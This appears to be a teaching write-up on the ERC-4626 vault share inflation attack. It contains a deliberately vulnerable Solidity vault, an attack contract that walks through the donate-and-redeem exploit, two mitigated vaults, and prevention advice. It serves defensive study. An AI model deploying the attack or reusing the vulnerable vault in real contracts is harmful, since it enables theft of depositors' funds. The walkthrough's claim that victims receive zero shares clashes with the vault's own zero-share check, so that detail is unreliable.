# ERC-4626 Inflation Attack

The ERC-4626 inflation attack (also called the "vault share inflation" or "first depositor" attack) exploits the share-to-asset ratio in tokenized vault contracts. In ERC-4626 vaults, users deposit assets and receive shares proportional to their deposit relative to the vault's total assets. When a vault is empty or has very few shares, an attacker can manipulate the exchange rate by "donating" assets directly to the vault (not through the deposit function), inflating the value of each share. This causes subsequent depositors to receive zero or near-zero shares due to integer rounding, effectively stealing their deposits.

The core mathematical issue:

```
shares = (depositAmount * totalShares) / totalAssets
```

If an attacker can make `totalAssets` very large while `totalShares` is very small (e.g., 1), then a normal deposit will compute to `shares = 0` due to integer division rounding down, and the depositor's assets are absorbed into the vault, benefiting the attacker who holds the only share.

## Example

### Vulnerable Vault: Basic ERC-4626 Without Inflation Protection

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import "@openzeppelin/contracts/token/ERC20/IERC20.sol";

/// @notice A simplified ERC-4626 vault vulnerable to the inflation attack.
contract VulnerableVault is ERC20 {
    IERC20 public immutable asset;

    constructor(IERC20 _asset) ERC20("Vault Share", "vSHARE") {
        asset = _asset;
    }

    function totalAssets() public view returns (uint256) {
        return asset.balanceOf(address(this));
    }

    /// @notice VULNERABLE: When totalSupply() is 0 or very small, an attacker
    /// can inflate the share price and steal subsequent deposits.
    function deposit(uint256 assets, address receiver) external returns (uint256 shares) {
        if (totalSupply() == 0) {
            shares = assets;  // first depositor gets 1:1
        } else {
            // This is where the attack bites:
            // If totalAssets() is artificially inflated via direct transfer,
            // shares will round down to 0 for small deposits.
            shares = (assets * totalSupply()) / totalAssets();
        }

        require(shares > 0, "Zero shares");
        asset.transferFrom(msg.sender, address(this), assets);
        _mint(receiver, shares);
    }

    function redeem(uint256 shares, address receiver) external returns (uint256 assets) {
        assets = (shares * totalAssets()) / totalSupply();
        _burn(msg.sender, shares);
        asset.transfer(receiver, assets);
    }
}
```

### Attack Walkthrough

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// @notice Demonstrates the inflation attack step by step.
contract InflationAttack {
    VulnerableVault public vault;
    IERC20 public token;

    constructor(address _vault, address _token) {
        vault = VulnerableVault(_vault);
        token = IERC20(_token);
    }

    function attack() external {
        // Step 1: Deposit a tiny amount (e.g., 1 wei) to get 1 share
        token.approve(address(vault), type(uint256).max);
        vault.deposit(1, address(this));
        // State: totalShares = 1, totalAssets = 1

        // Step 2: "Donate" a large amount directly to the vault (NOT through deposit)
        // This inflates totalAssets without minting new shares
        token.transfer(address(vault), 1_000_000e18);
        // State: totalShares = 1, totalAssets = 1_000_000e18 + 1

        // Step 3: When a victim deposits, say, 500_000e18:
        // shares = (500_000e18 * 1) / (1_000_000e18 + 1) = 0 (rounds down!)
        // The victim gets ZERO shares, and their 500_000e18 tokens are stuck in the vault.
        // The attacker can now redeem their 1 share for all vault assets.
    }

    // The attacker redeems to collect everything
    function collect() external {
        uint256 shares = vault.balanceOf(address(this));
        vault.redeem(shares, msg.sender);
    }
}
```

### Secure Vault: Multiple Mitigation Strategies

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import "@openzeppelin/contracts/token/ERC20/IERC20.sol";

/// @notice Vault with virtual offset to prevent the inflation attack.
/// This is the approach used by OpenZeppelin's ERC4626 implementation (v4.9+).
contract SecureVault is ERC20 {
    IERC20 public immutable asset;

    /// @notice Virtual offset: acts as if there are always some "virtual" shares
    /// and assets in the vault, making the initial exchange rate manipulation
    /// economically infeasible.
    uint8 private constant _DECIMALS_OFFSET = 3;

    constructor(IERC20 _asset) ERC20("Vault Share", "vSHARE") {
        asset = _asset;
    }

    function totalAssets() public view returns (uint256) {
        return asset.balanceOf(address(this));
    }

    function _decimalsOffset() internal pure returns (uint256) {
        return 10 ** _DECIMALS_OFFSET; // 1000
    }

    /// @notice Converts assets to shares using a virtual offset.
    /// The formula: shares = assets * (totalShares + virtualShares) / (totalAssets + virtualAssets)
    /// With virtual offsets, the attacker needs to donate ~1000x more to steal 1 unit,
    /// making the attack economically infeasible.
    function _convertToShares(uint256 assets) internal view returns (uint256) {
        uint256 supply = totalSupply();
        return (assets * (supply + _decimalsOffset())) /
               (totalAssets() + 1);
    }

    function _convertToAssets(uint256 shares) internal view returns (uint256) {
        uint256 supply = totalSupply();
        return (shares * (totalAssets() + 1)) /
               (supply + _decimalsOffset());
    }

    function deposit(uint256 assets, address receiver) external returns (uint256 shares) {
        shares = _convertToShares(assets);
        require(shares > 0, "Zero shares");
        asset.transferFrom(msg.sender, address(this), assets);
        _mint(receiver, shares);
    }

    function redeem(uint256 shares, address receiver) external returns (uint256 assets) {
        assets = _convertToAssets(shares);
        _burn(msg.sender, shares);
        asset.transfer(receiver, assets);
    }
}

/// @notice Alternative mitigation: "dead shares" approach.
/// The first depositor mints shares to the zero address, making it impossible
/// to own all shares.
contract DeadSharesVault is ERC20 {
    IERC20 public immutable asset;
    uint256 private constant MINIMUM_LIQUIDITY = 1000;
    bool private initialized;

    constructor(IERC20 _asset) ERC20("Vault Share", "vSHARE") {
        asset = _asset;
    }

    function totalAssets() public view returns (uint256) {
        return asset.balanceOf(address(this));
    }

    function deposit(uint256 assets, address receiver) external returns (uint256 shares) {
        if (!initialized) {
            // First deposit: mint MINIMUM_LIQUIDITY shares to dead address
            initialized = true;
            shares = assets - MINIMUM_LIQUIDITY;
            require(shares > 0, "Insufficient initial deposit");
            asset.transferFrom(msg.sender, address(this), assets);
            _mint(address(0xdead), MINIMUM_LIQUIDITY); // permanent "dead" shares
            _mint(receiver, shares);
        } else {
            shares = (assets * totalSupply()) / totalAssets();
            require(shares > 0, "Zero shares");
            asset.transferFrom(msg.sender, address(this), assets);
            _mint(receiver, shares);
        }
    }

    function redeem(uint256 shares, address receiver) external returns (uint256 assets) {
        assets = (shares * totalAssets()) / totalSupply();
        _burn(msg.sender, shares);
        asset.transfer(receiver, assets);
    }
}
```

## Preventative Techniques

1. **Virtual offset (recommended)**: Use OpenZeppelin's ERC-4626 implementation (v4.9+) which adds a virtual offset to the share/asset calculation. This makes the attack cost grow proportionally, rendering it uneconomical. The offset inflates the denominator so that donation-based manipulation requires an enormous (and unprofitable) capital outlay.

2. **Dead shares (Uniswap V2 style)**: On the first deposit, mint a small number of "dead" shares to the zero address. This ensures `totalSupply` can never be trivially small.

3. **Minimum initial deposit**: Require the first depositor to deposit a meaningful minimum amount, ensuring the initial share price is established at a reasonable level.

4. **Internal asset accounting**: Track deposited assets via an internal variable rather than relying on `balanceOf(address(this))`, which can be manipulated by direct transfers.

5. **Rounding protection**: Round share calculations in favor of the vault (round down on deposit, round up on withdrawal) to prevent rounding-based extraction.

## Real-World Incidents

- **Multiple ERC-4626 vault implementations** were found vulnerable during 2022-2023 audits. The issue was widely publicized after research by OpenZeppelin, MixBytes, and others.
- **Yearn V2 and similar yield aggregators** implemented mitigations after the theoretical attack was demonstrated.
- **OpenZeppelin addressed this in v4.9** (May 2023) by adding the virtual offset approach to their reference ERC-4626 implementation.

#

- [OpenZeppelin ERC-4626 Security Considerations](https://docs.openzeppelin.com/contracts/4.x/erc4626)
- [EIP-4626: Tokenized Vault Standard](https://eips.ethereum.org/EIPS/eip-4626)
- [MixBytes: ERC-4626 Inflation Attack](https://mixbytes.io/blog/overview-of-the-inflation-attack)
- [OpenZeppelin PR: Virtual Offset Mitigation](https://github.com/OpenZeppelin/openzeppelin-contracts/pull/3979)
